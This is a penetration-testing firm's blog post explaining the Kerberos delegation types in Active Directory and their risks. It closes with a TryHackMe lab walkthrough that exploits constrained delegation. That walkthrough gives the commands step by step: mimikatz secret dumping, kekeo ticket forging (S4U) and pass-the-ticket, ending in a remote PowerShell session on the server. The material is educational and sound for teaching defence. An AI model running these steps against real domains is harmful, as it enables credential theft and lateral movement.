Kerberos Delegation is a powerful authentication mechanism that allows users and services to securely access resources in an Active Directory environment.
  
**Topics covered:**
  
1. Basic principles of Kerberos Delegation
  
2. Types of delegations, their configuration and how they work
  
3. Exploiting constrained delegation
 
By exploring these topics one by one in our blog, you’ll gain a deep understanding of how Kerberos Delegation works and how to use it effectively. Don’t miss this opportunity to check out our [Active Directory Basics](https://redfoxsec.com/blog/active-directory-basics/) blog, where we covered the foundational overview of Active Directory. 

# **Basic Principles of Kerberos Delegation**

Delegation is the process of providing permission to any user or system to perform a specific task or access certain resources on behalf of another user or system.
  
In a Microsoft Windows Active Directory environment, delegation can be configured using the Kerberos authentication protocol. An example of this would be a web server that needs to access a SQL database hosted on the database server for the web application that it is hosting. Apart from this, multiple applications or services also use the delegation method. 
 
The following are examples of services that can be configured for delegation:  

> * **HTTP:** Used for web applications to allow pass-through authentication using AD credentials.

> * **CIFS:** Common Internet File System used for file sharing that allows delegation of users to shares.

> * **LDAP:** Used to delegate to the LDAP service for actions such as resetting a user’s password. 
 
> * **HOST:** Allows delegation of account for all activities on the host.
 
> * **MSSQL:** Allows user account delegation to the SQL service for pass-through database authentication. 

## **Types of Kerberos Delegation** 
 
**1) Unconstrained Kerberos Delegation**
  
**2) Constrained Kerberos Delegation**
  
**3) Resource-based Constrained Delegation**
 
**1) Unconstrained Delegation**
  
This type of delegation is the oldest and least safe one that Windows Server 2000 has to offer. Unconstrained Delegation allows a user or service to delegate authentication to another user or service without limitations on the scope of access granted. Here, the service is authorized to act on behalf of the user authenticated against the domain by acquiring a valid TGT from the client.

Let us see how we can configure the delegation to our local host. For Unconstrained Delegation, an object’s ‘userAccountControl’ attribute is updated to a ‘Trusted_For_Delegation’ flag. We could also use the GUI to configure the Delegation, in the Machine Account properties window on the delegation tab.

![image](https://github.com/Redfox-Secuirty/Attacking-Kerberos-Delegation/assets/173128884/6f3827e1-63ad-4501-98a7-d116f1a2fe5b)

Let us now look at how unrestricted delegation works in a host. When a user authenticates to the host with delegation enabled, the TGT from the Kerberos authentication is cached in memory. The host will then use this TGT as proof of the identity of the user to access other services within the domain. 
 
If an attacker is able to compromise a host that has Unconstrained Delegation enabled, they may try to force a privileged account to authenticate to the host.  This would allow them to intercept the generated TGT and impersonate the privileged service.
  
This delegation is unsafe because an attacker could easily hack into a single computer or user account and get access to TGT that was available in the cache, potentially giving them access to other services on the domain. 
 
**2) Constrained Delegation**
  
Due to the high risk of Unconstrained Delegation, Microsoft introduced Constrained Delegation in Windows Server 2003 to provide a safer form of delegation that services could use. When configured, Constrained Delegation restricts the services for which the specified server can act on behalf of a user.  

This can help when setting up specific domain service accounts to let other domain services use them. The Kerberos-constrained delegation also prevents your GMSAs (group-managed service accounts, which offer a more secure way to run automated tasks, services, and applications) from connecting to any or all services on behalf of the Active Directory users. 

Let’s see how we can configure this delegation for our local host. For Constrained Delegation, the object’s userAccountControl attribute is updated to the “TRUSTED_TO_AUTHENTICATE_FOR_DELEGATION” flag. Also, the ‘msDS-AllowedToDelegateTo’ attribute is updated to reflect the SPN configured on the delegation tab. We could also use the GUI to configure the Delegation, In the Machine Account properties window on the delegation tab. 

![image](https://github.com/Redfox-Secuirty/Attacking-Kerberos-Delegation/assets/173128884/1da53aac-39a7-453b-8ad9-1d2e8eb8757f)

Let’s discuss how this delegation works with a host. In constrained delegation, the user doesn’t authenticate to the Kerberos domain controller (KDC) directly. Instead, it will authenticate with the service first, and then the service will impersonate the user to access the requested resource. 
 
Constrained Delegation is not attack-proof since NTLM hashes and plain-text passwords can be hacked. An attacker could easily exploit the constrained delegation if he could compromise an AD account that has constrained delegation configured. By knowing the plaintext password or even just the NTLM hash of this account, an attacker will generate a TGT for this account, then use the TGT to execute a ticket-granting server (TGS) request for any non-sensitive user account to access the service as that user. 

**3) Resource-Based Constrained Delegation**
  
Microsoft introduced this delegation in 2012. Resource-Based Constrained Delegation (RBCD) once again provided additional restrictions on Kerberos Delegation for security. RBCD changes the delegation model entirely; instead of specifying which object can delegate to which service, the service now specifies which objects can delegate to it. This allows the service owner to control who can access it.
   
Let’s say that we have permission to configure RBCD for a service. This means we can set the AD object’s “msDS-AllowedToActOnBehalfOfOtherIdentity” attribute. We can populate this attribute with the details of an AD account we can access. To gain access to the service, we can generate a TGT for the account we control, allowing us to interact with this service.
  
To configure the Resource-Based constrained delegation, we have to give write permission to any user over a machine account (GenericAll/GenericWrite/WriteDacl/WriteProperty/etc) which can set the ‘msDS-AllowedToActOnBehalfOfOtherIdentity’ attribute on that host.
An attacker could compromise a non-privileged account on a host with access to a domain controller’s msDS-AllowedToActOnBehalfOtherIdentity attribute. After that, the attacker could create a new computer account (allowed due to the default MachineAccountQuota value). Then the attacker could use the same method as a Constrained Delegation attack to compromise the domain controller.
 
### **Exploiting Constrained Delegation**
  
For demonstration purposes, we are going to use the following TryHackMe lab: [Exploiting Active Directory.](https://tryhackme.com/room/exploitingad)  
We are on the THWRK1.za.tryhackme.loc domain computer and our user t2_caroline.dawson is a member of the ‘Tier 2 Admins’ Group, and this group is a member of the Local Administrator group on THWRK1, so our user has local admin privileges on this machine. Let’s start enumerating available delegations.

![image](https://github.com/Redfox-Secuirty/Attacking-Kerberos-Delegation/assets/173128884/14a6773b-c6f3-4972-8baf-ccf88c787b32)

![image](https://github.com/Redfox-Secuirty/Attacking-Kerberos-Delegation/assets/173128884/9f1e8d75-a48f-4e3d-a4ed-700ce6e8b5b0)

We can use the Get-NetUser cmdlet of PowerSploit. We import the PowerView module into our machine and then run the command with the TrustedtoAuth flag. 
  
This flag helps us to find the specific users with the ‘TRUSTED_TO_AUTH_FOR_DELEGATION’ property set on the useraccountcontrol attribute.
  
`Import-Module .\PowerView.ps1  `
`Get-NetUser –TrustedToAuth ` 

![image](https://github.com/Redfox-Secuirty/Attacking-Kerberos-Delegation/assets/173128884/f48fe78f-a877-4fd0-94fa-d01f10e435a4)

Here we can see that a user svcIIS has the TrustedtoAuth property set and has permission to access WSMAN and HTTP on that THMSERVER1 Domain Computer with his credentials. This means we can use the svcIIS user to delegate the machine and access the THMSERVER1.  

Now we can try searching for the svcIIS user password or any secret. Our user t2_caroline.dawson is a local admin, so we can use mimikatz to dump the LSA secrets to obtain potential passwords stored in the LSASS process. Now we start mimikatz.exe. 
 
`.\mimikatz.exe`  

![image](https://github.com/Redfox-Secuirty/Attacking-Kerberos-Delegation/assets/173128884/de339fcd-405e-41a5-b056-3d18fa5267c4)

As we can see in the above steps, our user has local admin privilege, so we can directly dump the secrets from our host using mimikatz. Mimikatz interacts with the registry hive to pull the clear text credentials stored in the LSA. To dump the secrets, we can use the lsadump command. 
 
`lsadump::secrets`  

![image](https://github.com/Redfox-Secuirty/Attacking-Kerberos-Delegation/assets/173128884/098c265c-5263-4dd0-aa09-a8dfa8f66de4)

After running the lsadump command, we found the password for the svcIIS user. 
 
Now that we can access the password associated with the svcIIS account, we can perform a Kerberos-constrained delegation attack.
   
We will use Kekeo to generate our tickets and then use Mimikatz to load those tickets into memory. Let’s start kekeo and start generating the tickets: 
 
`.\kekeo\x64\kekeo.exe`  

![image](https://github.com/Redfox-Secuirty/Attacking-Kerberos-Delegation/assets/173128884/99e6dce1-a55a-48b3-bfcb-bfeec6b54fe1)

We first need to generate a TGT that can be used to generate TGS tickets for services. We can use either HTTP or WSMAN. Now we will use the tgt::ask command to dump the TGT. 
 
`tgt::ask /user:svcIIS /domain:za.tryhackme.loc /password:<password>`

![image](https://github.com/Redfox-Secuirty/Attacking-Kerberos-Delegation/assets/173128884/dba8c007-8d14-4c6d-a39a-854a4a681b41)

We have successfully dumped the TGT for the svcIIS user. With the provided bloodhound file of the server in the lab, we discovered that svcIIS is a regular privileged user on THMSERVER1.   

After additional searching in BloodHound, we found that THMSERVER1 has two explicit groups with ‘Admin to’ rights on the THMSERVER1. This means that if we can delegate any users of that groups, we can get the admin privilege on THMSERVER1.  

![image](https://github.com/Redfox-Secuirty/Attacking-Kerberos-Delegation/assets/173128884/f4f69013-7b18-4dce-9dde-1460a091b382)

![image](https://github.com/Redfox-Secuirty/Attacking-Kerberos-Delegation/assets/173128884/c7ee7340-7e90-4a1c-bfdb-a16624ef2ee8)

A user, t1_trevor.jones, is a member of both groups. 

![image](https://github.com/Redfox-Secuirty/Attacking-Kerberos-Delegation/assets/173128884/94c53180-fdac-4e58-962e-23167a078a47)

Now that we have the TGT for the account and a user to delegate, we can forge TGS requests for that account and create a PSSession on THMSERVER1. We will use svcIIS user credentials to delegate user t1_trevor.jones.
  
Here we are using the tgs::s4u command of the kekeo tool to dump the TGS ticket.  

`tgs::s4u /tgt:TGT_svcIIS@ZA.TRYHACKME.LOC_krbtgt~za.tryhackme.loc@ZA.TRY`
`HACKME.LOC.kirbi /user:t1_trevor.jones /service:http/THMSERVER1.za.tryhackme.loc`  

![image](https://github.com/Redfox-Secuirty/Attacking-Kerberos-Delegation/assets/173128884/2c9bf718-f65e-43b6-b210-e7b6225d3d7c)

After dumping the TGS ticket, we can use mimikatz to import that ticket into our user session.
   
First, we must check our privileges using the following command: 
 
`privilege::debug`  

![image](https://github.com/Redfox-Secuirty/Attacking-Kerberos-Delegation/assets/173128884/8af2ef68-befc-47ec-b892-962a8fa92140)

After ensuring the privilege of our user, we can import the TGS ticket into our user session. For that, we can use the Kerberos::ptt command in mimikatz. 
 
`kerberos::ptt TGS_t1_trevor.jones@ZA.TRYHACKME.LOC_http~THMSERVER1.za.`
`[tryhackme.loc@ZA.TRYHACKME.LOC.kirbi](mailto:tryhackme.loc@ZA.TRYHACKME.LOC.kirbi)`

![image](https://github.com/Redfox-Secuirty/Attacking-Kerberos-Delegation/assets/173128884/9fcb7120-b4eb-4acf-9f64-4ca1ad18e191)

After running the mimikatz command, we will run klist to see our imported ticket.  

`klist`  

![image](https://github.com/Redfox-Secuirty/Attacking-Kerberos-Delegation/assets/173128884/12c9400c-6edd-4321-a33e-fa3cc35244b6)

The image above shows that the kirbi ticket is successfully imported into our machine. Now we run New-PSSession to check the available opened session.
  
`New-PSSession -ComputerName thmserver1.za.tryhackme.loc`  

![image](https://github.com/Redfox-Secuirty/Attacking-Kerberos-Delegation/assets/173128884/8e143339-d383-4608-9984-5bb3864cd21f)

Now we have a PowerShell session on the server THMSERVER1. Then we use the Enter-PSSession command to connect to that session and get a shell on THMSERVER1.  

`Enter-PSSession –ComputerName thmserver1.za.tryhackme.loc`  

![image](https://github.com/Redfox-Secuirty/Attacking-Kerberos-Delegation/assets/173128884/addc562f-6460-4808-8e21-05c0e8f26803)

We successfully got the session on THMSERVER1 as a t1_trevor.jones user.  

This blog has discussed delegation types and how a simple misconfiguration can allow attackers to exploit the whole server.
 
By partnering with Redfox Security, you’ll get the best security and technical skills required to execute an effective and thorough penetration test. Our offensive security experts have years of experience assisting organizations in protecting their digital assets through [penetration testing services](https://redfoxsec.com/services/). To schedule a call with one of our technical specialists, call 1-800-917-0850 now.

[Redfox Security](https://redfoxsec.com/) is a diverse network of expert security consultants with a global mindset and a collaborative culture. With a combination of data-driven, research-based, and manual testing methodologies, we proudly deliver robust security solutions.

“Join us on our journey of growth and development by signing up for our comprehensive [courses](https://training.redfoxsec.com/).”

